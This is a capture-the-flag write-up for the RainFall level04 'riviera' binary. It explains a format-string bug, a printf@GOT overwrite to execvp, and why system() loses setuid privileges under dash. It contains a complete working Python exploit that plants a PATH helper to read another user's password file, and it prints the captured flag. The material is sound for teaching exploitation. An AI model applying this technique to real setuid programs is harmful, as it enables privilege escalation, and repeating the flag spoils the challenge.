# RainFall level04 — `riviera` (Format String → GOT = execvp)

- **Goal**: As `level04`, obtain `/home/flag04/.pass` (uid 1021).
- **Flag**: `x0w8xdgapz3tjopq2s11a27yro7krazm`
- **Vulnerability**: `printf(log_buf[idx].tag)` in `display_entry` — format string (arbitrary write via `%n`).
- **Technique**: overwrite printf@GOT with **execvp** → run a PATH-planted helper ELF as euid=flag04.
- **Key lesson**: why `system()` **fails** and why `execvp` **works**.

---

## 1. Protections & Addresses

| Protection | State | Impact |
| --- | --- | --- |
| PIE | None (0x400000) | GOT at a fixed address |
| RELRO | Partial | GOT writable → overwrite |
| NX | Enabled | No shellcode |
| CET | Binary supports / CPU lacks | Not enforced |
| ASLR | Disabled | libc base `0x7ffff7c00000` |

```bash
nm -D libc.so.6 | grep -w execvp   # 0xef060   (note: the old write-up's 0xeefa0 was wrong)
nm -D libc.so.6 | grep -w system   # 0x058750
objdump -R riviera                 # printf@GOT = 0x404010
```
printf current value `0x7ffff7c60100`, system `..c58750`, execvp `..cef060`.

---

## 2. Vulnerability

```c
printf(log_buf[idx].tag);              // *** FORMAT STRING ***
// tag <= 31 bytes (fgets(tag,32)); printf(tag) is called TWICE
// (display_entry in handle_input + display_entry in flush_log) <- the key
```

**Arbitrary write**: put only format specifiers in `tag` (31B); put the **target address in `message`** (256B, read via `fgets` so NULs are preserved).
A PoC confirms `message[0:8]`=`%10$`, `message[8:16]`=`%11$`.

---

## 3. Why `system` fails and `execvp` works (core)

- `system("/bin/sh")` → internally runs `/bin/sh -c` = a **middle dash**.
- This environment's dash, when started in a setuid context (euid≠ruid), **drops both euid and saved-uid** (confirmed via `/proc/PID/status` showing `Uid: 1005 1005 1005 1005`). → even `-p` cannot recover (it's already dropped).
- **`execvp(file, argv)`** = find `file` in PATH and **execve** → replaces the current process (no dash). If the ELF is non-setuid, it **inherits the current euid (=1021)** → can read the flag.

> **The "tag = format string = filename" trick**: once GOT points at execvp, the 2nd `printf(tag)` becomes `execvp(tag, argv)`. `tag` has no `/`, so execvp searches PATH → place a **helper ELF named exactly `tag`** in PATH (`/home/level04`) and it runs.

> **gdb pitfall**: running a setuid binary under gdb makes the kernel disable setuid → the euid seen in gdb is fake. Always check **outside gdb via `/proc/PID/status`.**

---

## 4. Computing the GOT→execvp overwrite

```
execvp = ..cef060 → bytes 60 f0 ce f7    current = ..c60100 → 00 01 c6 f7
byte0:00→60, byte1:01→f0, byte2:c6→ce  (byte3=f7 unchanged)
```
Split into byte0 (`%hhn`) + bytes1:2 (`%hn`). Use **positional widths (`%1$Nc`)** — mixing plain `%Nc` with numbered specifiers corrupts glibc's arg indexing and smashes the stack.
> Hitting the exact `fgets(tag,32)` boundary (31B) breaks the final write → **keep it ≤30B.**

---

## 5. Exploit (self-contained)

```python
#!/usr/bin/env python3
# riviera: printf(tag) is called twice. 1st overwrites printf@GOT with execvp via
# format string; 2nd becomes execvp(tag) -> runs PATH-planted helper (named == tag)
# as flag04 (execvp preserves euid). Helper reads the flag via syscalls.
import os, re, struct, subprocess, sys

HOME, RIVIERA = "/home/level04", "/home/level04/riviera"
FLAG = "/home/flag04/.pass"
GOT  = 0x404010                                         # printf@GOT (objdump -R)
base = int(subprocess.check_output(
    ["grep","-m1","libc.so.6","/proc/self/maps"]).split(b"-")[0], 16)   # ASLR off
EXECVP = base + 0xef060

b0, w = EXECVP & 0xff, (EXECVP >> 8) & 0xffff
TAG = ("%%1$%dc%%10$hhn%%1$%dc%%11$hn" % (b0, w-b0)).encode()   # positional widths
assert len(TAG) <= 31 and b"/" not in TAG
helper = os.path.join(HOME, TAG.decode("latin-1"))

open("/tmp/h.c","w").write(
    '#include <fcntl.h>\n#include <unistd.h>\n'
    'int main(void){char b[256];int f=open("%s",O_RDONLY);if(f<0)return 1;ssize_t n;'
    'while((n=read(f,b,sizeof b))>0){if(write(1,b,n)<0)return 1;}return 0;}\n' % FLAG)
subprocess.run(["gcc","-O2","-o",helper,"/tmp/h.c"], stderr=subprocess.DEVNULL, check=True)

msg = struct.pack("<Q", GOT) + struct.pack("<Q", GOT+1)
env = {**os.environ, "PATH": HOME + ":" + os.environ.get("PATH","")}
out = subprocess.run([RIVIERA], input=TAG+b"\n"+msg+b"\n", env=env,
                     stdout=subprocess.PIPE, stderr=subprocess.STDOUT, timeout=8).stdout
try: os.remove(helper)
except OSError: pass
m = re.search(rb"[a-z0-9]{32}", out)
print("\n[+] flag04 = %s" % (m.group(0).decode() if m else "FAIL"))
```

**The helper ELF must never use `system`/`sh`** — it reads via raw open+read syscalls (embedded above).

**Result:** `x0w8xdgapz3tjopq2s11a27yro7krazm`

---

## 6. Likely Q&A

- **Why GOT overwrite (not ROP)?** → The bug is a format string, not a stack BOF → `%n` arbitrary write is the natural path.
- **Why does system fail?** → The `/bin/sh -c` middle dash drops both euid and saved-uid → not even `-p` recovers.
- **Why execvp?** → execve replaces the process without a dash → euid=flag04 is kept.
- **Measuring euid?** → gdb disables setuid → check outside gdb via `/proc/PID/status`.

## References
- dash privilege drop: https://blog.cmpxchg8b.com/2013/08/security-debianisms.html
- `execvp(3)`: https://man7.org/linux/man-pages/man3/exec.3.html
- Format strings: https://axcheron.github.io/exploit-101-format-strings/

> **Fact-check**: `execvp=0xef060`, `system=0x058750`, printf GOT `0x404010`, flag04 uid 1021 — measured on this machine (ASLR off, glibc 2.39). Re-measure elsewhere with `nm -D`/`objdump -R`/`/proc/PID/status`.
